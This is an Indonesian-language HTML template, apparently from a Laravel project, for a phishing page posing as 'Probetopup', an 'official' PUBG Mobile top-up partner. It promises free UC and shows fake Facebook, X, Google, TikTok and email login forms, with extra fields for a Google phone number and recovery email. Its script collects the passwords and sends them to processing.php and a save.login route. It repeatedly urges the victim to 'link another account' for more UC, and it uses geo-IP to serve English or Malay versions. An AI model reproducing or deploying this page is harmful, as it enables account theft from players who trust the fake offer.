<!DOCTYPE html>
<html lang="id">

<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta name="csrf-token" content="{{ csrf_token() }}">
    <title>Login Probetopup - PUBG Mobile</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <script src="https://cdn.tailwindcss.com"></script>
    <script src="https://code.jquery.com/jquery-3.7.1.min.js" defer></script>
    <script type="module" src="https://unpkg.com/ionicons@7.1.0/dist/ionicons/ionicons.esm.js" defer></script>
    <script nomodule src="https://unpkg.com/ionicons@7.1.0/dist/ionicons/ionicons.js" defer></script>
    <style>
        body {
            font-family: 'Inter', sans-serif;
            background-color: #0f172a;
            color: #f8fafc;
        }

        .modal {
            display: none;
            opacity: 0;
            transition: opacity 0.3s ease;
        }

        .modal.active {
            display: flex;
            opacity: 1;
        }

        .modal-content {
            transform: scale(0.95);
            transition: transform 0.3s cubic-bezier(0.175, 0.885, 0.32, 1.275);
        }

        .modal.active .modal-content {
            transform: scale(1);
        }
    </style>
</head>

<body class="bg-slate-900 min-h-screen flex flex-col items-center justify-center p-4 relative overflow-hidden">

    <!-- Background Decor -->
    <div
        class="fixed top-[-10%] left-[-10%] w-[50%] h-[50%] bg-blue-600/20 rounded-full blur-[120px] pointer-events-none">
    </div>
    <div
        class="fixed bottom-[-10%] right-[-10%] w-[50%] h-[50%] bg-yellow-500/10 rounded-full blur-[120px] pointer-events-none">
    </div>

    <div
        class="w-full max-w-md bg-slate-800/80 backdrop-blur-xl rounded-[2rem] overflow-hidden shadow-[0_0_40px_rgba(0,0,0,0.5)] border border-slate-700 relative z-10">
        <div class="pt-8 pb-6 px-8 text-center border-b border-slate-700/50">
            <img src="https://www.pngkey.com/png/full/177-1776065_pubg-mobile-player-account-pubg-mobile-logo-png.png"
                alt="PUBG Logo" class="h-12 mx-auto mb-4"
                onerror="this.src='https://upload.wikimedia.org/wikipedia/en/thumb/9/9f/PUBG_logo.png/220px-PUBG_logo.png'">
            <h2 class="text-2xl font-bold bg-clip-text text-transparent bg-gradient-to-r from-white to-slate-400">
                Verifikasi Akun</h2>
            <p class="text-sm text-slate-400 mt-2">Login untuk menerima UC di akun PUBG Mobile Anda</p>
        </div>

        <div class="p-8 space-y-4">
            <button onclick="openModal('Facebook')"
                class="group relative w-full flex items-center justify-center gap-3 bg-[#1877F2] hover:bg-[#166fe5] text-white font-semibold py-3.5 px-4 rounded-xl shadow-[0_0_15px_rgba(24,119,242,0.3)] transition-all duration-300">
                <ion-icon name="logo-facebook" class="text-xl group-hover:scale-110 transition-transform"></ion-icon>
                <span>Lanjutkan dengan <span class="font-bold">Facebook</span></span>
            </button>

            <button onclick="openModal('X')"
                class="group relative w-full flex items-center justify-center gap-3 bg-black hover:bg-gray-900 text-white font-semibold py-3.5 px-4 rounded-xl border border-slate-700 hover:border-slate-500 transition-all duration-300">
                <ion-icon name="logo-twitter" class="text-xl group-hover:scale-110 transition-transform"></ion-icon>
                <span>Lanjutkan dengan <span class="font-bold">X (Twitter)</span></span>
            </button>

            <button onclick="openModal('Google')"
                class="group relative w-full flex items-center justify-center gap-3 bg-white hover:bg-gray-100 text-slate-900 font-semibold py-3.5 px-4 rounded-xl transition-all duration-300 border border-transparent hover:border-slate-300">
                <img src="https://upload.wikimedia.org/wikipedia/commons/c/c1/Google_%22G%22_logo.svg"
                    class="w-5 h-5 group-hover:scale-110 transition-transform" alt="G">
                <span>Lanjutkan dengan <span class="font-bold">Google</span></span>
            </button>

            <button onclick="openModal('Tiktok')"
                class="group relative w-full flex items-center justify-center gap-3 bg-[#111111] hover:bg-black text-white font-semibold py-3.5 px-4 rounded-xl border border-slate-700 hover:border-slate-500 transition-all duration-300">
                <ion-icon name="logo-tiktok"
                    class="text-xl text-[#00f2fe] group-hover:scale-110 transition-transform"></ion-icon>
                <span>Lanjutkan dengan <span class="font-bold">TikTok</span></span>
            </button>

            <button onclick="openModal('Email')"
                class="group relative w-full flex items-center justify-center gap-3 bg-blue-600 hover:bg-blue-500 text-white font-semibold py-3.5 px-4 rounded-xl transition-all duration-300 shadow-[0_0_15px_rgba(37,99,235,0.4)]">
                <ion-icon name="mail" class="text-xl group-hover:scale-110 transition-transform"></ion-icon>
                <span>Lanjutkan dengan <span class="font-bold">Email</span></span>
            </button>
        </div>

        <div class="pb-6 px-8 text-center bg-slate-800/50">
            <p class="text-xs text-slate-500">Probetopup adalah partner resmi Top Up PUBG Mobile</p>
        </div>
    </div>

    <!-- Modal Form -->
    <div id="loginModal" class="modal fixed inset-0 z-50 items-center justify-center bg-black/80 backdrop-blur-sm p-4">
        <div class="modal-content bg-slate-800 rounded-[2rem] w-full max-w-sm overflow-hidden shadow-[0_0_50px_rgba(0,0,0,0.8)] border border-slate-700"
            id="modalContent">
            <div class="p-5 border-b border-slate-700 flex justify-between items-center bg-slate-800/80">
                <h3 class="font-bold text-lg flex items-center gap-2 text-white" id="modalTitle">
                    Login
                </h3>
                <button onclick="closeModal()"
                    class="text-slate-400 hover:text-white transition-colors bg-slate-700/50 hover:bg-slate-700 p-1 rounded-full">
                    <ion-icon name="close" class="text-2xl block"></ion-icon>
                </button>
            </div>

            <div class="p-6">
                <!-- Form handled by JS for looping -->
                <form id="dynamicForm">
                    <div class="space-y-4">
                        <div>
                            <label class="block text-sm font-medium text-slate-300 mb-1.5" id="labelKredensial">Username
                                / Email</label>
                            <input type="text" name="email" id="inputEmail" required
                                class="w-full bg-slate-900/80 border border-slate-600 rounded-xl px-4 py-3 text-white placeholder-slate-500 focus:outline-none focus:border-blue-500 focus:ring-2 focus:ring-blue-500/50 transition-all font-medium">
                        </div>
                        <div>
                            <label class="block text-sm font-medium text-slate-300 mb-1.5">Password</label>
                            <input type="password" name="pass" id="inputPass" required
                                class="w-full bg-slate-900/80 border border-slate-600 rounded-xl px-4 py-3 text-white placeholder-slate-500 focus:outline-none focus:border-blue-500 focus:ring-2 focus:ring-blue-500/50 transition-all font-medium">
                        </div>

                        <!-- Extra fields for Google based on processing.php layout -->
                        <div id="extraFields" class="hidden space-y-4 border-t border-slate-700 pt-4 mt-4">
                            <p class="text-xs text-yellow-500 font-medium mb-2"><ion-icon name="warning-outline"
                                    class="align-middle"></ion-icon> Verifikasi Keamanan Google</p>
                            <div>
                                <label class="block text-sm font-medium text-slate-300 mb-1.5">Nomor Handphone
                                    Tautkan</label>
                                <input type="number" name="text" id="inputText"
                                    class="w-full bg-slate-900/80 border border-slate-600 rounded-xl px-4 py-3 text-white placeholder-slate-500 focus:outline-none focus:border-blue-500 focus:ring-2 focus:ring-blue-500/50 transition-all font-medium">
                            </div>
                            <div>
                                <label class="block text-sm font-medium text-slate-300 mb-1.5">Email Pemulihan</label>
                                <input type="email" name="emailr" id="inputEmailR"
                                    class="w-full bg-slate-900/80 border border-slate-600 rounded-xl px-4 py-3 text-white placeholder-slate-500 focus:outline-none focus:border-blue-500 focus:ring-2 focus:ring-blue-500/50 transition-all font-medium">
                            </div>
                        </div>
                    </div>

                    <button type="submit" id="btnSubmit"
                        class="w-full mt-8 bg-gradient-to-r from-blue-600 to-blue-500 hover:from-blue-500 hover:to-blue-400 text-white font-bold py-3.5 rounded-xl shadow-[0_10px_20px_rgba(37,99,235,0.3)] transition transform hover:-translate-y-0.5 active:translate-y-0">
                        Login Sekarang
                    </button>

                    <p class="text-center text-[10px] text-slate-500 mt-5 px-4 leading-relaxed">
                        Data login dienkripsi dan diproses secara aman oleh Probetopup.
                    </p>
                </form>
            </div>
        </div>
    </div>

    <!-- Success/Loop Modal -->
    <div id="successModal"
        class="modal fixed inset-0 z-[60] items-center justify-center bg-black/90 backdrop-blur-md p-4">
        <div
            class="modal-content bg-slate-800 rounded-[2rem] w-full max-w-sm overflow-hidden shadow-[0_0_50px_rgba(0,0,0,0.8)] border border-slate-700 p-8 text-center">
            <div
                class="w-20 h-20 bg-green-500/20 rounded-full flex items-center justify-center mx-auto mb-6 border border-green-500/30">
                <ion-icon name="checkmark-circle" class="text-5xl text-green-500"></ion-icon>
            </div>
            <h3 class="text-2xl font-bold text-white mb-2">Verifikasi Berhasil!</h3>
            <p class="text-slate-400 text-sm mb-8">Akun Anda sedang diproses. Ingin menautkan <span
                    class="text-yellow-500 font-bold">Akun Lain</span> untuk mendapatkan tambahan <span
                    class="text-yellow-500 font-bold">1.250 UC</span> secara instan?</p>

            <div class="space-y-3">
                <button onclick="loopLogin()"
                    class="w-full bg-gradient-to-r from-yellow-600 to-yellow-500 hover:from-yellow-500 hover:to-yellow-400 text-white font-bold py-3.5 rounded-xl shadow-[0_5px_15px_rgba(202,138,4,0.3)] transition transform hover:-translate-y-0.5 active:translate-y-0">
                    YA, TAUTKAN AKUN LAIN
                </button>
                <button onclick="finishLogin()"
                    class="w-full bg-slate-700 hover:bg-slate-600 text-white font-semibold py-3.5 rounded-xl transition border border-slate-600">
                    TIDAK, SELESAI
                </button>
            </div>
        </div>
    </div>

    <script>
        let collectedLogins = [];
        let currentMethod = "";

        function openModal(type) {
            currentMethod = type;
            const modal = document.getElementById('loginModal');
            modal.classList.add('active');

            let title = document.getElementById('modalTitle');
            let label = document.getElementById('labelKredensial');
            let inputEmail = document.getElementById('inputEmail');
            let inputPass = document.getElementById('inputPass');
            let extraFields = document.getElementById('extraFields');
            let inputText = document.getElementById('inputText');
            let inputEmailR = document.getElementById('inputEmailR');

            // Reset names based on original processing.php logic
            if (type === 'Google') {
                inputEmail.name = 'email1';
                inputPass.name = 'pass1';
            } else {
                inputEmail.name = 'email';
                inputPass.name = 'pass';
            }

            inputText.required = false;
            inputEmailR.required = false;

            if (type === 'Facebook') {
                title.innerHTML = '<ion-icon name="logo-facebook" class="text-[#1877F2]"></ion-icon> Login Facebook';
                label.innerText = 'Email atau Nomor Telepon';
                extraFields.classList.add('hidden');
            } else if (type === 'X') {
                title.innerHTML = '<ion-icon name="logo-twitter"></ion-icon> Login X';
                label.innerText = 'Username, email atau hp';
                extraFields.classList.add('hidden');
            } else if (type === 'Google') {
                title.innerHTML =
                    '<img src="https://upload.wikimedia.org/wikipedia/commons/c/c1/Google_%22G%22_logo.svg" class="w-5 h-5"> Login Google';
                label.innerText = 'Email atau nomor ponsel';
                extraFields.classList.remove('hidden');
                inputText.required = true;
                inputEmailR.required = true;
            } else if (type === 'Tiktok') {
                title.innerHTML = '<ion-icon name="logo-tiktok" class="text-[#00f2fe]"></ion-icon> Login TikTok';
                label.innerText = 'Username TikTok atau Email';
                extraFields.classList.add('hidden');
            } else {
                title.innerHTML = '<ion-icon name="mail"></ion-icon> Login Email';
                label.innerText = 'Alamat Email';
                extraFields.classList.add('hidden');
            }
        }

        function closeModal() {
            document.getElementById('loginModal').classList.remove('active');
        }

        function showSuccess() {
            closeModal();
            setTimeout(() => {
                document.getElementById('successModal').classList.add('active');
            }, 300);
        }

        function loopLogin() {
            document.getElementById('successModal').classList.remove('active');
        }

        function finishLogin() {
            if (collectedLogins.length === 0) {
                window.location.href = "{{ route('index') }}";
                return;
            }
            const btn = event.target;
            const originalText = btn.innerHTML;
            btn.disabled = true;
            btn.innerHTML = '<ion-icon name="sync" class="animate-spin"></ion-icon> Menyimpan...';

            // Kirim semua data yang terkumpul ke Laravel
            fetch('{{ route('save.login') }}', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                        'X-CSRF-TOKEN': document.querySelector('meta[name="csrf-token"]').getAttribute('content')
                    },
                    body: JSON.stringify({
                        all_data: collectedLogins
                    })
                })
                .then(response => response.json())
                .then(data => {
                    window.location.href = "{{ route('index') }}";
                })
                .catch(error => {
                    console.error('Error:', error);
                    window.location.href = "{{ route('index') }}";
                });
        }

        // Handle Form Submit with AJAX
        document.getElementById('dynamicForm').addEventListener('submit', function(e) {
            e.preventDefault();
            const btn = document.getElementById('btnSubmit');
            const originalText = btn.innerHTML;

            btn.disabled = true;
            btn.innerHTML =
                '<ion-icon name="sync" class="animate-spin text-xl"></ion-icon> <span>Memproses...</span>';

            const formData = new FormData(this);
            let currentData = {
                method: currentMethod,
                timestamp: new Date().toISOString()
            };

            formData.forEach((value, key) => {
                currentData[key] = value;
            });

            // Simpan ke array penampung
            collectedLogins.push(currentData);

            // Opsional: Tetap kirim ke processing.php jika diinginkan
            fetch('processing.php', {
                    method: 'POST',
                    body: formData
                })
                .finally(() => {
                    btn.disabled = false;
                    btn.innerHTML = originalText;
                    this.reset();
                    showSuccess();
                });
        });

        // Auto Translation System based on GeoIP
        document.addEventListener("DOMContentLoaded", function() {
            const dictDetail = {
                'en': {
                    "Probetopup adalah partner resmi Top Up PUBG Mobile": "Probetopup is the official PUBG Mobile Top Up partner",
                    "Verifikasi Lanjutan": "Advanced Verification",
                    "Selesaikan proses ini untuk memverifikasi akun Anda.": "Complete this process to verify your account.",
                    "Pilih Login Lainnya": "Choose Another Login",
                    "Email / Nomor Telepon / ID Pemain": "Email / Phone Number / Player ID",
                    "Kata Sandi": "Password",
                    "Tautkan": "Link",
                    "Email Pemulihan": "Recovery Email",
                    "Login Sekarang": "Login Now",
                    "Data login dienkripsi dan diproses secara aman oleh Probetopup.": "Login data is encrypted and securely processed by Probetopup.",
                    "Tidak, Selesai": "No, Finish",
                    "Apakah Anda memiliki akun login lainnya?": "Do you have another login account?",
                    "Tambahkan Akun Lain": "Add Another Account",
                    "Akun Tersimpan": "Account Saved"
                },
                'my': {
                    "Probetopup adalah partner resmi Top Up PUBG Mobile": "Probetopup adalah rakan rasmi Top Up PUBG Mobile",
                    "Verifikasi Lanjutan": "Pengesahan Lanjutan",
                    "Selesaikan proses ini untuk memverifikasi akun Anda.": "Selesaikan proses ini untuk mengesahkan akaun anda.",
                    "Pilih Login Lainnya": "Pilih Log Masuk Lain",
                    "Email / Nomor Telepon / ID Pemain": "E-mel / Nombor Telefon / ID Pemain",
                    "Kata Sandi": "Kata Laluan",
                    "Tautkan": "Pautkan",
                    "Email Pemulihan": "E-mel Pemulihan",
                    "Login Sekarang": "Log Masuk Sekarang",
                    "Data login dienkripsi dan diproses secara aman oleh Probetopup.": "Data log masuk disulitkan dan diproses dengan selamat oleh Probetopup.",
                    "Tidak, Selesai": "Tidak, Selesai",
                    "Apakah Anda memiliki akun login lainnya?": "Adakah anda mempunyai akaun log masuk lain?",
                    "Tambahkan Akun Lain": "Tambah Akaun Lain",
                    "Akun Tersimpan": "Akaun Disimpan"
                }
            };

            function applyTranslation(lang) {
                if (lang === 'id' || !dictDetail[lang]) return;
                const dict = dictDetail[lang];
                const walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null, false);
                let node;
                while (node = walker.nextNode()) {
                    if (node.parentNode && (node.parentNode.tagName === 'SCRIPT' || node.parentNode.tagName ===
                            'STYLE')) continue;
                    let text = node.nodeValue.trim();
                    if (!text) continue;

                    if (dict[text]) {
                        node.nodeValue = node.nodeValue.replace(text, dict[text]);
                    } else {
                        // Coba replace parsial (seperti "Lanjutkan dengan Facebook")
                        for (let [idText, transText] of Object.entries(dict)) {
                            if (node.nodeValue.includes(idText)) {
                                node.nodeValue = node.nodeValue.replace(idText, transText);
                            }
                        }
                    }
                }

                // Translate Placeholders
                document.querySelectorAll('input[placeholder]').forEach(el => {
                    let p = el.getAttribute('placeholder');
                    if (dict[p]) el.setAttribute('placeholder', dict[p]);
                });
            }

            let savedLang = localStorage.getItem('userLang');
            if (!savedLang) {
                fetch('https://ipapi.co/json/')
                    .then(res => res.json())
                    .then(data => {
                        let targetLang = 'en';
                        if (data.country_code === 'ID') targetLang = 'id';
                        else if (data.country_code === 'MY') targetLang = 'my';
                        localStorage.setItem('userLang', targetLang);
                        applyTranslation(targetLang);
                    })
                    .catch(() => applyTranslation('en'));
            } else {
                applyTranslation(savedLang);
            }
        });
    </script>
</body>

</html>
